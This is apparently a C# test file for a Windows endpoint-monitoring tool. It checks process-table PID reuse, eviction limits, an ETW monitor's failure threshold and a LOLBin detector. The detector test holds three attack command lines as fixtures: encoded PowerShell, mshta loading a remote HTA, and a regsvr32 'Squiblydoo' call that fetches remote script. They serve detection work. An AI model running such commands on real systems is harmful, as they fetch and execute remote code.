using WinAppGuard.Core.Diagnostics.Processes;

namespace WinAppGuard.Architecture.Tests;

/// <summary>
/// 6.0：PID 复用与进程生命周期归因。
/// </summary>
public sealed class ProcessTableTests
{
    [Fact]
    public void ResolvesByTimeWindowWhenPidIsReused()
    {
        var table = new ProcessTable();
        var firstStart = new DateTime(2026, 1, 1, 10, 0, 0, DateTimeKind.Utc);
        var firstStop = firstStart.AddMinutes(1);
        var secondStart = firstStart.AddMinutes(2);

        table.AddStart(Entry(4242, @"C:\A\first.exe", firstStart));
        table.AddStop(4242, firstStop);
        table.AddStart(Entry(4242, @"C:\B\second.exe", secondStart));

        var first = table.Resolve(4242, firstStart.AddSeconds(10));
        var second = table.Resolve(4242, secondStart.AddSeconds(10));

        Assert.True(first.Exact);
        Assert.EndsWith("first.exe", first.Entry!.ImagePath, StringComparison.OrdinalIgnoreCase);

        Assert.True(second.Exact);
        Assert.EndsWith("second.exe", second.Entry!.ImagePath, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void GapBetweenProcessesIsNotGuessed()
    {
        var table = new ProcessTable();
        var start = new DateTime(2026, 1, 1, 10, 0, 0, DateTimeKind.Utc);
        var stop = start.AddMinutes(1);

        table.AddStart(Entry(100, @"C:\A\a.exe", start));
        table.AddStop(100, stop);

        // 10 分钟窗口会保留“最近结束”的记录，但必须标记为不确定。
        var result = table.Resolve(100, stop.AddMinutes(2));

        Assert.False(result.Exact);
        Assert.NotNull(result.Entry);
    }

    [Theory]
    [InlineData("powershell.exe", "powershell -enc AAAA", "LOLBIN-POWERSHELL-ENCODED")]
    [InlineData("mshta.exe", "mshta https://example.test/a.hta", "LOLBIN-MSHTA-REMOTE")]
    [InlineData("regsvr32.exe", "regsvr32 /s /u /i:http://x scrobj.dll", "LOLBIN-REGSVR32-SQUIBLYDOO")]
    public void LolbinMatcherReturnsRuleId(string name, string command, string expected)
    {
        var path = Path.Combine(Path.GetTempPath(), name);

        Assert.Equal(expected, LolbinMatcher.Match(path, command));
    }

    [Fact]
    public void EvictsOldestWhenAllPidsAreActive()
    {
        var clock = new FakeClock(new DateTime(2026, 1, 1, 10, 0, 0, DateTimeKind.Utc));
        var table = new ProcessTable(clock);
        var start = clock.UtcNow;

        for (var i = 0; i < 9000; i++)
        {
            table.AddStart(Entry(i, $@"C:\Tools\p{i}.exe", start.AddSeconds(i)));
        }

        Assert.True(table.Count <= 8192, $"count={table.Count}");
        Assert.True(table.EvictedCount > 0);
        Assert.Null(table.Resolve(0, start.AddSeconds(1)).Entry);
    }

    [Fact]
    public void SeededLongLivedProcessIsEvictedAfterActivePeers()
    {
        var clock = new FakeClock(new DateTime(2026, 1, 1, 10, 0, 0, DateTimeKind.Utc));
        var table = new ProcessTable(clock);

        // 模拟 SeedSnapshot：开机就存在、启动时间很早的系统进程。
        table.AddStart(new ProcessTraceEntry
        {
            Pid = 4,
            ParentPid = 0,
            ImagePath = @"C:\Windows\System32\System",
            StartUtc = clock.UtcNow.AddDays(-30),
            LastEventUtc = clock.UtcNow,
            IsSeeded = true,
        });

        for (var i = 0; i < 9000; i++)
        {
            table.AddStart(Entry(100 + i, $@"C:\Tools\p{i}.exe", clock.UtcNow.AddSeconds(i)));
        }

        Assert.NotNull(table.ResolveCurrent(4).Entry);
        Assert.True(table.EntryCount <= 8192, $"entries={table.EntryCount}");
        Assert.True(table.EvictedCount > 0);
    }

    [Fact]
    public void StoppedEntriesAreEvictedBeforeActiveOnes()
    {
        var clock = new FakeClock(new DateTime(2026, 1, 1, 10, 0, 0, DateTimeKind.Utc));
        var table = new ProcessTable(clock);
        var start = clock.UtcNow.AddMinutes(-2);
        var stop = clock.UtcNow.AddMinutes(-1);

        table.AddStart(new ProcessTraceEntry
        {
            Pid = 4,
            ParentPid = 0,
            ImagePath = @"C:\Windows\System32\System",
            StartUtc = clock.UtcNow.AddDays(-30),
            LastEventUtc = clock.UtcNow,
            IsSeeded = true,
        });

        for (var i = 0; i < 9000; i++)
        {
            table.AddStart(Entry(100 + i, $@"C:\Tools\p{i}.exe", start));
            table.AddStop(100 + i, stop);
        }

        Assert.NotNull(table.ResolveCurrent(4).Entry);
        Assert.True(table.EntryCount <= 8192, $"entries={table.EntryCount}");
    }

    [Fact]
    public void EtwMonitorFaultsAfterConsecutiveParseFailures()
    {
        using var monitor = new ProcessEtwMonitor(new ProcessTable());

        for (var i = 0; i < 49; i++)
        {
            monitor.NoteParseFailure();
        }

        Assert.False(monitor.Faulted);

        monitor.NoteParseFailure();

        Assert.True(monitor.Faulted);
        Assert.False(string.IsNullOrWhiteSpace(monitor.LastError));
    }

    private sealed class FakeClock : WinAppGuard.Core.Time.IClock
    {
        public FakeClock(DateTime utcNow)
        {
            UtcNow = utcNow;
        }

        public DateTime UtcNow { get; }
    }

    private static ProcessTraceEntry Entry(int pid, string path, DateTime start) => new()
    {
        Pid = pid,
        ParentPid = 0,
        ImagePath = path,
        StartUtc = start,
    };
}
